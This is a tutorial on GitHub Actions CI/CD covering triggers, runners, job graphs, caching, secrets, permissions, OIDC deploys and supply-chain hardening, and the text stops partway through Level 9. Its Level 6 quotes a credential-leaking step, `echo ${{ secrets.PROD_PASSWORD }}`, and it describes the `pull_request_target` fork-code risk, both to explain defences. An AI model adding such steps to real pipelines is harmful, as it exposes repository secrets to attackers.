# GitHub Actions — CI/CD: The Complete Ladder

GitHub Actions is GitHub's built-in automation platform. A workflow is a YAML file checked into your repository that tells GitHub: when to run, where to run, and what to do. GitHub handles scheduling, runner provisioning, logging, and integration with the rest of the platform — you write declarative YAML and push. By the end of this lesson you will be able to read and hand-author workflows, wire triggers precisely, understand exactly how data flows between steps and jobs, build fast pipelines with matrices/caching/artifacts, handle credentials safely, eliminate duplication with reusable workflows and composite actions, deploy without long-lived keys via OIDC, harden a pipeline against real attack classes, and — at the top — architect fast, observable pipelines across an entire organization.

The ten levels build strictly on each other: 1–2 give you the skeleton and the ignition system; 3–4 give you the runner model and orchestration; 5–6 give you breadth/speed and security fundamentals; 7–8 give you DRY abstractions and keyless deploys; 9–10 harden the pipeline and scale it. Nothing here is invented — it's a synthesis of the ladder's concepts, rubric, and lesson bodies. Where the source material hedges on numbers (limits, quotas, retention days), that hedge is preserved: verify current GitHub docs.

## How to use this lesson

Read it top to bottom once for the full arc, then treat each level as a reference you return to. Since this is read aloud and discussed by voice, ask to pause and go deeper on any level's "Teaching" section, or ask for a live example of any YAML pattern. Each level ends with a "Prove it" — the hands-on artifact that would demonstrate real mastery, useful as a discussion anchor.

## The 10-Level Map

| Level | Tier | Capability |
|---|---|---|
| 1 | Beginner | Read/write the workflow → job → step hierarchy; distinguish `run` vs `uses`; navigate the Actions tab |
| 2 | Beginner | Wire `on:` triggers precisely: push/PR/dispatch/schedule, filters, `pull_request` vs `pull_request_target` |
| 3 | Novice | Understand the ephemeral runner model; pass data via `GITHUB_OUTPUT`/`GITHUB_ENV`; pin toolchains |
| 4 | Novice | Build multi-job DAGs with `needs`, `if:` conditionals, status functions, concurrency groups |
| 5 | Intermediate | Matrix builds for breadth; caching for speed; artifacts for durable handoff |
| 6 | Intermediate | Handle `GITHUB_TOKEN` and secrets safely; apply least-privilege `permissions:` |
| 7 | Advanced | Eliminate duplication via reusable workflows (`workflow_call`) and composite actions |
| 8 | Advanced | Keyless deploys via OIDC; protected environments with approval gates |
| 9 | Expert | Harden supply chain: SHA pinning, script-injection defense, `pull_request_target` risk, self-hosted runner threat model |
| 10 | Master | Diagnose and cut critical-path latency; standardize and secure at org scale; instrument observability |

---

## Level 1 — Anatomy of a Workflow: Jobs, Steps, and the YAML That Runs Them

**Capability:** Read an existing `.github/workflows` YAML file and explain what it does; recognize workflow → job → step; distinguish `run:` from `uses:`; know jobs run in parallel by default on separate machines; navigate the Actions tab.

**Concepts in this cluster:** the `.github/workflows` directory as the activation mechanism; the workflow file as a YAML document; the three-level hierarchy; `run` vs `uses` steps; jobs default to parallel on separate machines; reading the Actions tab (run → job → step logs).

### Teaching

GitHub Actions is convention-driven: drop a `.yml`/`.yaml` file at exactly `.github/workflows/<name>.yml` and GitHub auto-registers it — no dashboard activation step. A repo can have many independent workflow files (`ci.yml`, `deploy.yml`, `release.yml`).

Every workflow has, at minimum: a `name:` (shows in the Actions tab — always set it or GitHub uses the ugly file path), an `on:` block (triggers, the subject of Level 2), and a `jobs:` map. `jobs:` keys are job identifiers you choose; **jobs run in parallel by default**, each spun up on a separate freshly-provisioned VM with nothing shared between them — no filesystem, no environment variables, no state. This is the single fact everything else in the ladder builds on.

Every job needs `runs-on:` (e.g. `ubuntu-latest`, `windows-latest`, `macos-latest`) — there is no default, and omitting it fails validation before the workflow even starts. Inside a job, `steps:` is an ordered YAML list executing top-to-bottom **on the same machine**; if one step fails, later steps are skipped by default (unless you use conditionals from Level 4).

A step is either:
- **`run:`** — a shell command executed directly on the runner (bash by default on Linux/macOS, PowerShell on Windows; multi-line via the `|` block scalar). Each line runs in the same step's shell session but **each step is its own fresh subprocess** — critically, `export FOO=bar` in step 1 does *not* survive into step 2 (that's Level 3's problem to solve).
- **`uses:`** — invokes a prepackaged, versioned action in `{owner}/{repo}@{ref}` form, e.g. `actions/checkout@v4`. Actions are external code; always pin a version ref. Common ones: `actions/checkout` (clones the repo — must run before any step reading repo files), `actions/setup-node`/`setup-python`, `actions/cache`, `actions/upload-artifact`.

The hierarchy, summarized: workflow (the file, has name+triggers) → job (one machine, ordered steps) → step (`run` or `uses`). Everything from matrices to OIDC deploys is a refinement of this skeleton, never a replacement.

Reading the Actions tab: a workflow run shows job boxes with checkmarks; click a job to see its ordered steps (GitHub auto-inserts "Set up job" and "Complete job" bookends); click a step to expand its timestamped log. Debug by reading from the bottom of a failing step's log upward.

**Common pitfalls:** wrong directory name (must be exactly `.github/workflows/`, dot included); YAML indentation errors (whitespace-sensitive — a linter or the GitHub Actions VS Code extension catches these); forgetting `runs-on:`; assuming shell state persists between steps; omitting `@version` on a `uses:` line; assuming two jobs run in a specific order (they're parallel unless you add `needs:`, Level 4); forgetting `actions/checkout` must precede any step that reads repo files.

**Prove it:** Hand-author (no template) a workflow with two jobs — one prints a greeting via `run`, one checks out the repo via `actions/checkout` — push it, and narrate from the Actions tab logs which step did what, proving the two jobs ran on different machines (different hostnames in the logs).

---

## Level 2 — Triggers and Events: Making Workflows Fire at the Right Time

**Capability:** Write `on:` blocks using `push`, `pull_request`, `workflow_dispatch`, `schedule`; filter by branch/tag/path; understand why `pull_request_target` carries write permissions that `pull_request` does not; add dispatch inputs; read the `github` context.

**Concepts in this cluster:** the `on:` key and common events; branch/tag/path filtering; `pull_request` vs `pull_request_target`; manual dispatch with typed inputs; the `github` context object; scheduled runs and their reliability caveats.

### Teaching

`on:` can be a single event string, a list, or (most commonly in real projects) a map of event names to filter configs. When an event happens in GitHub, it's routed asynchronously to matching workflows — the push itself doesn't block waiting for the workflow.

**Filters** narrow *when* an event fires your workflow, and they combine as AND, not OR:
- **Branch filters** (`branches`/`branches-ignore`, mutually exclusive with each other) — glob patterns like `main`, `release/**`.
- **Tag filters** (`tags`/`tags-ignore`) — the standard release-pipeline gate.
- **Path filters** (`paths`/`paths-ignore`) — fire only if a changed file matches, essential in monorepos so a docs-only push doesn't rerun the whole suite. If you combine `branches` and `paths`, *both* must match — a push to `main` touching only `README.md` won't fire a workflow filtered to `paths: [src/**]`.

**`workflow_dispatch`** adds a manual "Run workflow" button plus an API endpoint, with typed `inputs` (`string`, `boolean`, `choice`, `number`) accessed via `github.event.inputs.<name>` or the more modern `inputs` context. The workflow file containing the trigger must exist on the branch you're dispatching from.

**`schedule`** uses five-field UTC cron syntax and always evaluates against the *default branch*. Two honest reliability caveats: GitHub may delay scheduled runs under load (don't rely on exact timing), and GitHub disables scheduled workflows on inactive repositories (you get a warning email first).

**`pull_request` vs `pull_request_target`** is the load-bearing security distinction of this level. `pull_request` runs in the context of the PR's *head* branch (the contributor's code) with a **read-only token and no secrets** — the safe default. `pull_request_target` runs in the context of the *base* branch with a **full write-scope token and secret access**, designed for tasks like posting PR comments. The danger: if a `pull_request_target` workflow checks out and executes the fork's code, you've handed an untrusted contributor full secret access. Default to `pull_request`; treat `pull_request_target` as "here be dragons" until you specifically need write access and understand the risk (this returns in full force at Level 9).

The **`github` context** exposes `github.event_name`, `github.ref` (full ref like `refs/heads/main` or `refs/pull/42/merge`), `github.sha`, `github.actor`, `github.repository`, and `github.event` (the full webhook payload — structure differs per event type). Printing these at the start of any nontrivial workflow is the cheapest debugging investment you can make. `toJSON(github.event)` dumps the whole payload for inspection.

Events also have **activity types** (e.g. `pull_request` defaults to `opened`, `synchronize`, `reopened`) narrowable via `types: [...]`.

**Common pitfalls:** unfiltered `on: push` firing on every branch (noise + wasted minutes); scheduled workflow silently never firing because the file isn't merged to the default branch; reaching for `pull_request_target` out of habit when `pull_request` was meant; assuming `branches`+`paths` is OR logic (it's AND); dispatch input showing blank because the workflow file isn't present on the selected branch; assuming schedules fire at the exact second.

**Prove it:** Build one workflow firing on three triggers — push to main, any pull_request, manual workflow_dispatch with a string input — with an early step printing `github.event_name`, `github.ref`, and the dispatch input, proving from logs which trigger fired and what context it carried.

---

## Level 3 — The Runner Model: Where Steps Execute and How Data Flows Between Them

**Capability:** Choose the right `runs-on:` OS; know the workspace is fresh per job; set `env:` at workflow/job/step scope; pass outputs forward via `GITHUB_OUTPUT`; share variables via `GITHUB_ENV`; identify default env vars; pin a toolchain with `setup-*` actions.

**Concepts in this cluster:** GitHub-hosted runners and `runs-on` labels; the ephemeral fresh-VM-per-job guarantee; workspace and preinstalled tooling; `env:` at three scopes; `GITHUB_OUTPUT` and step outputs; `GITHUB_ENV` for cross-step env; default environment variables; `setup-*` actions.

### Teaching

Think of a runner as a temp worker for one afternoon: shows up to a blank desk, does exactly the task sheet, leaves, and the desk is wiped before the next temp arrives. GitHub provisions a fresh VM per job, clones nothing by default (until `actions/checkout` runs), executes steps in order, then discards the whole machine. No memory between jobs; no shared filesystem across jobs unless you explicitly move data via artifacts (Level 5) or job outputs (Level 4).

**Choosing an OS:** `ubuntu-latest`/`windows-latest`/`macos-latest` are rolling labels — GitHub updates which specific image they resolve to over time, so for stability-sensitive work pin a versioned label (`ubuntu-22.04`) rather than `latest`, and check current docs since these change. Linux is fastest/cheapest/most-preinstalled; reach for Windows/macOS only when the project genuinely needs that OS.

**Preinstalled tooling vs. pinning:** runner images ship with a broad toolchain (multiple Node/Python/Java versions, Docker, git), documented per-image in `actions/runner-images`. But *which* version `node` resolves to drifts with image updates — this is exactly why **`setup-*` actions** (`setup-node`, `setup-python`, `setup-java`, `setup-go`) exist: they download the requested version, add it to `PATH`, and set ecosystem env vars, decoupling your pinned version from whatever the image defaults to. Always place `setup-*` steps *before* any step that needs the toolchain — steps execute strictly in order.

**Environment variable scope** — three levels, narrower wins: workflow-level `env:` (all jobs), job-level `env:` (that job's steps), step-level `env:` (just that step). A step-level var shadows job-level, which shadows workflow-level.

**Default environment variables** GitHub injects automatically into every step (read-only, no config needed): `GITHUB_REPOSITORY`, `GITHUB_SHA`, `GITHUB_REF`, `GITHUB_ACTOR`, `GITHUB_WORKSPACE` (the checkout path), `RUNNER_OS`, plus `GITHUB_OUTPUT` and `GITHUB_ENV` (the two mechanisms below).

**Why plain `export` fails across steps:** each step's `run:` block is a fresh subprocess; exports die when that subprocess exits. This is the single most common runner-model mistake for people coming from shell scripting.

**`GITHUB_OUTPUT`** — an env var pointing to a temp file. A step (which must have an `id:`) writes `key=value` lines to it (`echo "tag=v1.2.3" >> "$GITHUB_OUTPUT"`, no spaces around `=`); later steps in the *same job* read it via `${{ steps.<id>.outputs.<key> }}`. Multi-line values use a heredoc delimiter (`echo "key<<EOF" ... echo "EOF"`). This replaced the deprecated `::set-output::` workflow-command syntax.

**`GITHUB_ENV`** — same file mechanism, but the key-value pairs become plain shell env vars (`$FOO`, no expression syntax) for every *subsequent* step in the job — not the same step that wrote them. Replaced the deprecated `::set-env::`.

Use `GITHUB_OUTPUT` for discrete named values (especially ones destined to become job outputs for cross-job use); use `GITHUB_ENV` for ambient values many later steps implicitly read as plain env vars.

**Common pitfalls:** missing `id:` on the writing step (silently empty output, no error); using `export` instead of `GITHUB_ENV`; using the deprecated `::set-output::`/`::set-env::` syntax; assuming `ubuntu-latest` is version-stable; trying to pass data between *jobs* via `GITHUB_OUTPUT` alone (it's job-scoped — cross-job needs the `outputs:` block, Level 4); spaces around `=` in the output file corrupting the key/value; running `setup-*` after the steps that need it.

**Prove it:** One job where step A computes a value and writes it to `GITHUB_OUTPUT`, step B reads that via the `steps` context and also reads a variable exported through `GITHUB_ENV`, and a `setup-*` action pins a language version — proving data flowed between steps on the same fresh runner.

---

## Level 4 — Orchestrating Jobs: needs, Conditionals, and the Build Graph

**Capability:** Chain jobs with `needs:` into a dependency graph; thread outputs between jobs; write `if:` expressions with status functions; set up concurrency groups; tune `fail-fast`/`continue-on-error`.

**Concepts in this cluster:** sequencing jobs with `needs` to form a DAG; sharing job-level outputs; `if:` with `success()`/`failure()`/`always()`/`cancelled()`; status-check short-circuiting; concurrency groups; `fail-fast` vs `continue-on-error`; `needs` creates ordering while parallelism stays the default elsewhere.

### Teaching

Without `needs:`, every job races in parallel — fine for independent work, wrong for a real pipeline where build feeds test feeds deploy. `needs: build` (a job name, or `needs: [build, test]` for multiple) makes a job wait for its parents to complete **successfully**; if a parent fails, the dependent job is skipped entirely (no runner allocated, no minutes charged — shown as "skipped" with a grey icon). The resulting graph is a DAG; GitHub rejects workflows that would create a cycle.

**Important nuance:** `needs` only enforces ordering/wait semantics — it does not move files. And **`needs` only exposes direct parents in the `needs` context** — if `deploy` only lists `needs: test` but wants `build`'s outputs too, it must list `needs: [build, test]` even though `test` already transitively depends on `build`.

**Job outputs** — the chain is always three links: a step writes to `$GITHUB_OUTPUT` (with an `id:`) → the job's `outputs:` block maps `steps.<id>.outputs.<key>` to a named job output → the downstream job reads `needs.<job>.outputs.<name>`. Job outputs are strings only; serialize structured data with `toJSON()`/`fromJSON()`, or use an artifact (Level 5) for large payloads.

**`if:` expressions** gate whether a job or step runs at all — Actions' own small expression language (`${{ }}`, optional inside `if:`) with operators (`==`, `&&`, `||`, `!`), string functions (`contains()`, `startsWith()`, `format()`), and context access (`github.ref`, `needs.<job>.result`).

**Status functions** are the crucial subtlety:
- `success()` — all upstream `needs:` jobs succeeded. **This is the implicit default** wrapped around any `if:` that doesn't name a status function — so `if: github.ref == 'refs/heads/main'` is secretly `if: success() && github.ref == 'refs/heads/main'`.
- `failure()` — at least one upstream job failed or was cancelled.
- `always()` — runs regardless of upstream outcome; **required** for cleanup/notification jobs, or they silently skip on any failure.
- `cancelled()` — the run was explicitly cancelled.

`needs.<job>.result` gives the precise per-job outcome (`success`/`failure`/`cancelled`/`skipped`) for finer-grained logic than the blanket status functions.

**`continue-on-error: true`** absorbs a step's failure so the job still succeeds — distinct from `if: always()`, which just bypasses the skip; use sparingly, only for genuinely optional diagnostics.

**Concurrency groups** act as a named mutex:
```yaml
concurrency:
  group: ${{ github.workflow }}-${{ github.ref }}
  cancel-in-progress: true
```
`cancel-in-progress: true` kills the in-flight run for the same group when a new one arrives (right for CI/PRs — you want the latest commit, old runs are waste); `false` (default) queues the new run behind the existing one (right for deploys — you want serial, ordered execution, not a half-cancelled deploy leaving infrastructure inconsistent).

**Common pitfalls:** forgetting `if:` defaults to `success()` (cleanup/notify jobs silently never run on failure — must add `always()` explicitly); missing `id:` on the output-writing step (silently empty downstream); `cancel-in-progress: true` on a deploy job (race conditions, no rollback logic); passing non-string job outputs without `toJSON()`/`fromJSON()`; listing only the transitive dependency in `needs:` when you also need to *read* the deeper parent's outputs; confusing `needs.<job>.result == 'success'` (per-job check) with `success()` (aggregate check).

**Prove it:** A three-job pipeline (build → test → deploy) where deploy runs only if test succeeded AND ref is main, build exposes a job output deploy consumes, and a concurrency group cancels in-progress runs on new commits — proven by triggering both passing and failing scenarios.

---

## Level 5 — Matrix Builds, Caching, and Artifacts: Breadth and Speed

**Capability:** Fan a job across versions/OSes with a matrix; tune it with `include`/`exclude`/`max-parallel`; cache dependencies with a good key and `restore-keys`; distinguish caching from artifacts; upload/download artifacts across jobs.

**Concepts in this cluster:** matrix strategy, `include`/`exclude`, `max-parallel`/`fail-fast` tuning; dependency caching mechanics and what makes a good cache key; caching vs. artifacts distinction; uploading/downloading artifacts between jobs; cache scope/eviction at a qualitative level.

### Teaching

Three genuinely different concerns get conflated by intermediate practitioners if you're not careful: **breadth** (does it work everywhere?), **speed** (can repeat runs skip redundant work?), and **deliberate output** (what do I actually want to keep?). A matrix solves breadth, a cache solves speed, an artifact solves deliberate output. None substitutes for another.

**Matrix strategy:** `strategy.matrix` doesn't run your job once — it runs it N times in parallel, once per combination, each on its own fresh runner:
```yaml
strategy:
  matrix:
    node-version: [18, 20, 22]
    os: [ubuntu-latest, windows-latest]
```
Six jobs (3×2). Values are available as `${{ matrix.node-version }}` etc., used to parameterize `runs-on:`, setup actions, anything. `exclude` removes specific unwanted combinations from the cartesian product; `include` adds extra one-off combinations beyond it. `fail-fast: true` (the default) cancels remaining matrix jobs the instant one fails — good for fast PR feedback, bad while debugging cross-platform issues (set `fail-fast: false` to see every combination's actual result). `max-parallel` caps concurrent matrix jobs to avoid queuing behind your own concurrency limit.

**Caching mechanics** (`actions/cache`) operate in two phases. **Restore** (start of run): look for an exact `key` match; if none, walk `restore-keys` in order doing a *prefix* match, restoring the most recent match found (even if stale) — this is a deliberate graceful degradation, not a bug. **Save** (end of run): only fires if the primary key was a miss; a hit means the cache was already fresh, so nothing is re-saved.

A good cache key balances two properties in tension: specific enough to avoid restoring wrong-branch/wrong-dependency content, stable enough to actually hit next run. The canonical pattern:
```
${{ runner.os }}-npm-${{ hashFiles('**/package-lock.json') }}
```
`runner.os` scopes by platform (a macOS cache is useless on Windows — especially for `node_modules` with native binaries), the tool name namespaces your caches, and `hashFiles()` fingerprints the lockfile so the key changes exactly when dependencies change. `restore-keys` provides the fallback prefix (e.g. `${{ runner.os }}-npm-`) so a lockfile change still gets a *partial* hit — you download only the delta, not everything from scratch.

**Artifacts** (`actions/upload-artifact`/`download-artifact`) are a deliberate handoff, not a speedup. Upload takes a name+path, stores it in GitHub's artifact storage scoped to the current run; it survives the job's end and is retrievable by later jobs (via `needs:` for ordering guarantees) or humans, for a configurable retention period (check current docs for the default).

The distinction crystallized: cache is a speed optimization that *may miss* (degraded but functional run); artifact is a deliberate output whose absence should *fail* the job that needs it. Ask "would I be sad if this vanished tomorrow?" — if yes, artifact; if no, cache. Never upload `node_modules` as an artifact to skip `npm ci` downstream — that's coupling jobs to install state and burning storage quota for something a cache already does better.

**Common pitfalls:** caching the wrong path (cache the tool's own cache dir — `~/.npm`, `~/.cache/pip`, `~/.m2/repository` — not your project's install target, which has OS-specific native binaries); a cache key too broad (`npm-cache` alone shares across branches/OSes/dependency-sets, restoring stale state); a cache key too specific (including `github.sha` means every commit is a cold start — the SHA belongs in artifact names, not cache keys); treating an artifact as a cache or vice versa; `fail-fast: true` hiding cross-platform-only bugs; forgetting `needs:` before a download-artifact step (confusing "artifact not found" errors); hardcoding a build-job language version that the test matrix showed was actually problematic.

**Prove it:** A matrix job testing across multiple language versions and ≥2 OSes with one excluded combination, a dependency cache keyed on lockfile hash with sensible `restore-keys`, and an artifact uploaded in one job and downloaded in a dependent job — proving a cache hit on the second run and the artifact handoff across jobs.

---

## Level 6 — Secrets, the GITHUB_TOKEN, and Least-Privilege Permissions

**Capability:** Store and inject repo/org/environment secrets; understand `GITHUB_TOKEN`'s default scope; narrow it with `permissions:`; know why secrets can still leak; know fork PRs don't get secrets by default; grant only what a job actually needs.

**Concepts in this cluster:** repository/org/environment secrets and injection; the automatic `GITHUB_TOKEN` and default scope; `permissions:` to scope the token per workflow/job; secret masking and its limits; the fork firewall; least privilege.

### Teaching

Picture a building where every contractor defaults to a master key card — convenient, and exactly the wrong default once you think about blast radius. `GITHUB_TOKEN` is GitHub's version of that master card: minted automatically per job, short-lived (expires when the job ends), authenticating as `github-actions[bot]`. Its permissions come from two places: the repo/org default setting ("read and write" vs. "read-only", configurable in Settings → Actions), and your workflow's `permissions:` block, which overrides that default per workflow or per job.

**The `permissions:` map** sets named scopes (`contents`, `packages`, `pull-requests`, `issues`, `id-token`, `statuses`, `deployments`, `checks`, and others — verify the current full list) to `read`/`write`/`none`. Critically: **specifying any scope sets every unmentioned scope to `none`** — so `permissions: {contents: read}` is a safe, self-documenting baseline, not an incomplete one. `permissions: read-all`/`write-all` are blanket shorthands. The recommended pattern is a restrictive workflow-level baseline (`contents: read`) with job-level overrides only on the jobs that genuinely need more:
```yaml
permissions:
  contents: read       # workflow baseline

jobs:
  publish:
    permissions:
      contents: read
      packages: write  # only this job
```

**Secrets** exist at three scopes: **repository** secrets (all workflows in that repo), **organization** secrets (scoped to all/selected/policy-matched repos — good for shared credentials), and **environment** secrets (attached to a named environment like `production`, available only to jobs that declare `environment: production` — this becomes central at Level 8). Reference any secret via `${{ secrets.NAME }}`; GitHub masks its value in logs (`***`), but masking is a last-resort safety net, not permission to print it — never interpolate a secret directly into a `run:` command string; pass it through `env:` instead so it stays out of the logged command and only touches the (unlogged) environment.

**The fork firewall:** a `pull_request` trigger fired from a forked repo gets a **read-only token and zero secrets**, regardless of your `permissions:` block — full stop. This is deliberate: a malicious contributor could otherwise add `run: echo ${{ secrets.PROD_PASSWORD }}` to exfiltrate credentials. This is why open-source CI splits concerns: `pull_request` handles build/test (no secrets needed, safe for forks), and any privileged action (posting comments, deploying) needs a separate, carefully-scoped mechanism — the subject of Level 9's `pull_request_target` deep dive.

**Common pitfalls:** omitting `permissions:` entirely and silently inheriting write-all; printing a secret via `echo` inside `run:` (masking is not a license — any log shipper or artifact capturing raw output is a leak vector); storing secrets in plaintext in the repo (`.env` committed "just for testing"); expecting secrets in fork-triggered PR runs; elevating the whole workflow's permissions instead of just the one job that needs it; using `GITHUB_TOKEN` to push a commit and being confused when it doesn't trigger downstream workflows (deliberate loop-prevention — use a PAT or GitHub App token if you need that); rotating a secret mid-run (in-flight jobs keep the old, now-invalid value — expected); confusing `GITHUB_TOKEN` (repo-scoped only) with a PAT (needed for cross-repo operations).

**Prove it:** Take a workflow implicitly relying on a broad token, add `permissions: {contents: read}` plus exactly what one real step needs (e.g. `packages: write`), store a credential as a secret and consume it without it appearing in logs, and show the run still succeeds.

---

## Level 7 — DRY Pipelines: Reusable Workflows and Composite Actions

**Capability:** Call reusable workflows via `workflow_call` with typed inputs/outputs/secrets; write composite actions bundling steps behind one `uses:`; explain the key difference; version and publish your own; choose the right abstraction.

**Concepts in this cluster:** reusable workflows via `workflow_call` (incl. `secrets: inherit`); composite actions bundling steps; the called-workflow-spawns-jobs vs. composite-runs-inline-as-steps distinction; `action.yml` schema; versioning/publishing.

### Teaching

Duplicated build-and-lint YAML across five repos rots the same way five construction crews reinventing framing technique rots — a fix in one place doesn't propagate, and eighteen months later nobody remembers why repo three does it differently. GitHub Actions gives two "procedure card" mechanisms, and getting their difference right is the whole lesson.

**Composite actions** live in `action.yml` (repo root, or a subdirectory if bundling several), with a defined schema: `inputs` (always string-typed, accessed inside as `${{ inputs.name }}` — a distinct context from `workflow_dispatch`'s `github.event.inputs`), `outputs` (each pointing to `${{ steps.<id>.outputs.<name> }}`), and `runs: {using: "composite", steps: [...]}`. Two footguns unique to composite actions: **every `run:` step must declare an explicit `shell:`** (no inheritance from the runner defaults the way a normal workflow gets one), and **composite actions cannot read the `secrets` context directly** — a secret must be passed in as an input by the caller.

The load-bearing fact: **a composite action's steps run inline, in the caller's job, on the caller's runner** — same filesystem, same environment, same `GITHUB_TOKEN`. No new runner, no job boundary. It's reusable *steps*.

**Reusable workflows** are ordinary `.github/workflows/*.yml` files that add `on: workflow_call` as a trigger, with typed `inputs` (`string`/`boolean`/`number` — stricter typing than composite-action inputs), a `secrets:` block (secrets must be explicitly declared and passed by the caller, unless the caller uses `secrets: inherit` to blanket-pass everything — convenient but reduces auditability, since you can no longer tell from the file which secrets it actually consumes), and `outputs:` referencing job outputs. Callers invoke with `uses: org/repo/.github/workflows/file.yml@ref` **at the job level** (not step level). Crucially: **the called workflow spawns its own separate job(s) on their own runner(s)** — a real job boundary, billed as separate job-minutes, appearing as its own node in the run graph.

The mental shortcut: **composite action = reusable steps** (same runner, inherits secrets automatically, strings only); **reusable workflow = reusable jobs** (separate runner, secrets must be explicit or inherited wholesale, typed inputs, can itself contain multiple jobs). Reach for a composite action for inline step reuse; reach for a reusable workflow when callers shouldn't have to reconstruct a whole job pipeline (or need different runners for different parts, e.g. lint on Ubuntu, build on macOS — impossible inside one composite action, trivial as separate jobs in a reusable workflow).

**Versioning:** both are referenced by ref (tag/branch/SHA). Convention: a moving major-version tag (`@v1`, `@v2`) for non-breaking updates, a new major tag for breaking changes — same pattern as marketplace actions. `@main` always gets the latest, convenient but risky (a bad merge breaks every caller immediately). For internal org-wide sharing, many teams pin to a SHA for security (foreshadowing Level 9).

**Common pitfalls:** forgetting `shell:` in a composite action's `run:` step (hard error); trying `${{ secrets.X }}` directly inside `action.yml` (silently empty — must come in as an input); confusing `workflow_call` boolean-typed inputs with their stringified form inside a `run:` shell block (`if [ "${{ inputs.x }}" = "true" ]`, not bash-native boolean); expecting a reusable workflow's `$GITHUB_ENV`/step summary to be visible in the calling job (it's a separate runner — nothing crosses the job boundary except declared `outputs:`, via the three-layer chain: step → `$GITHUB_OUTPUT` → job `outputs:` → workflow `outputs:` → caller's `needs.<job>.outputs.<name>`); using `@main` for shared actions in production; nesting reusable-workflow calls too deeply (GitHub enforces a max depth — verify current docs; composite actions don't count against it); `secrets: inherit`'s audit-trail blind spot.

**Prove it:** Extract a repeated build-and-lint sequence into both a composite action (`action.yml` with inputs/outputs) and a reusable workflow (`workflow_call` with declared inputs and secrets), have a caller invoke each, and write a short note on when you'd reach for one versus the other.

---

## Level 8 — Keyless Deploys: OIDC, Environments, and Approval Gates

**Capability:** Exchange a short-lived OIDC token for cloud credentials (`id-token: write`); configure cloud-side trust scoped to repo/branch/environment claims; define protected deployment environments; scope secrets per environment; understand approval gates.

**Concepts in this cluster:** OIDC to eliminate long-lived secrets; cloud-side trust configuration on repo/branch/environment claims; deployment environments with protection rules (required reviewers, wait timers, branch restrictions); environment-scoped secrets; approval gates; `id-token: write` + OIDC together.

### Teaching

A long-lived cloud API key stored as a GitHub secret is a liability: if it leaks, it works until manually rotated, with no record of who used it or when. OIDC replaces the "master key" with a "photo ID checked against a trusted authority": GitHub mints a short-lived, signed JWT identifying the exact run (repo, branch, environment); the cloud provider — pre-configured to trust GitHub's OIDC issuer — validates the JWT's claims against a trust policy and, if they match, issues a temporary, narrowly-scoped credential. No stored secret, no rotation burden, and a leaked JWT is worthless because it has already (or will shortly) expire and future JWTs only go to the real runner in the real context.

**The mechanics:** a job with `permissions: {id-token: write}` can call GitHub's OIDC endpoint (via `ACTIONS_ID_TOKEN_REQUEST_URL`/`_TOKEN`); cloud-provider actions like `aws-actions/configure-aws-credentials` or `google-github-actions/auth` do this on your behalf. The JWT carries claims: `iss` (GitHub's OIDC issuer URL), **`sub`** (the primary scoping handle, formatted differently depending on trigger — e.g. `repo:acme/myapp:environment:production` when the job targets an environment, vs. `repo:acme/myapp:ref:refs/heads/main` for a plain branch push), `repository`, `ref`, `environment`, `job_workflow_ref`, and `aud` (cloud-specific audience). The cloud side (an AWS IAM OIDC provider + role trust policy, a GCP Workload Identity Pool/Provider, an Azure federated credential on an App Registration) is configured once, outside GitHub, to check these claims — most importantly, requiring `sub` to *exactly* match your repo+environment, so a job that doesn't target that environment gets a flat 403 even with the same `id-token: write` permission.

**`id-token: write`** must be granted explicitly (default is no ability to request a token at all) — following the least-privilege pattern from Level 6, usually alongside `contents: read` for the checkout most deploy jobs need.

**GitHub Environments** (Settings → Environments) add the human half of "keyless + gated." A named environment (e.g. `production`) can carry: **required reviewers** (one or more people/teams who must click Approve before the job proceeds — note GitHub disallows the triggering user from being the sole approver of their own deploy), a **wait timer** (mandatory delay even after approval, giving an abort window), **deployment branch rules** (only `main` may deploy here), and **environment secrets** (available only to jobs declaring `environment: production`, and only after the gate passes). A job with `environment: production` pauses in a `waiting` state, notifies reviewers, and records the eventual approval in a permanent, person-attributed deployment history.

Putting it together: OIDC eliminates the stored secret; the environment gate ensures deliberate human intent before the (temporary, scoped) credential is even requested. Neither alone is the modern baseline — together they are.

**Common pitfalls:** forgetting `id-token: write` on the specific deploy job (declaring `permissions:` anywhere drops every unlisted scope to `none`); trust-policy `sub` mismatch (debug by decoding the JWT — remove the debug step before merging, since it prints the raw token); environment-name case/spelling mismatch between the workflow YAML, GitHub settings, and the cloud trust policy's `sub` condition; expecting a solo triggering user to also be the sole approver (GitHub blocks self-approval); environment secrets appearing empty because the job doesn't actually declare `environment: production` (transitively depending via `needs:` isn't enough); artifact-download failures because the deploy job is missing `needs: build`; storing a role ARN or Workload Identity Provider name as a *secret* instead of a *variable* (they're identifiers, not credentials — hiding them in `***` costs debuggability for zero security gain); reaching for `pull_request_target` to make OIDC work on fork PRs without understanding the resulting risk (better pattern: merge to main first, then deploy).

**Prove it:** Configure a protected `production` environment with a required reviewer, wire a deploy job to it, replace a stored cloud secret with an OIDC exchange (`id-token: write` + cloud-side trust scoped to the environment), then trigger a deploy and show it pausing for approval before assuming cloud credentials — no long-lived key stored anywhere.

---

## Level 9 — Hardening the Supply Chain: Pinning, Injection, and Self-Hosted Runners

**Capability:** Pin third-party actions to a full commit SHA; recognize and fix script-injection via env-indirection; explain `pull_request_target` write-token pitfalls on fork PRs; articulate self-hosted runner risks and mitigations; audit/restrict org-level action allowlists.

**Concepts in this cluster:** third-party actions as supply-chain risk; SHA pinning vs. mutable tags; the script-injection bug class and the env-indirection fix; `pull_request_target` write-token pitfalls; least-privilege org defaults; self-hosted runner risks (persistent state, untrusted fork code) and ephemerality/isolation strategies; auditing/restricting allowed actions.

### Teaching

Your CI pipeline is a factory with write access to your code and your credentials — treat every `uses:` line as an outside contractor walking in the door, and every `${{ }}` interpolated into a `run:` block as a stranger speaking commands directly into a microphone wired to the machinery.

**Why tags are not pins:** a Git tag is a mutable ref — the action owner (or anyone who compromises their repo) can force-move `v2` to point at entirely different code, and your next run silently executes it. A **full 40-character commit SHA** (`uses: owner/action@a1b2c3d...`) is immutable — that exact tree is cryptographically fixed; GitHub's own hardening guidance recommends this for any third-party action. Keep the human-readable version as a trailing comment (`@a1b2c3d... # v4.0.0`) so you know what to consider upgrading to — and use Dependabot's `github-actions` ecosystem to automate keeping the SHA *and* comment in sync (drift between them, where the comment lies about what's actually pinned, is its own pitfall).

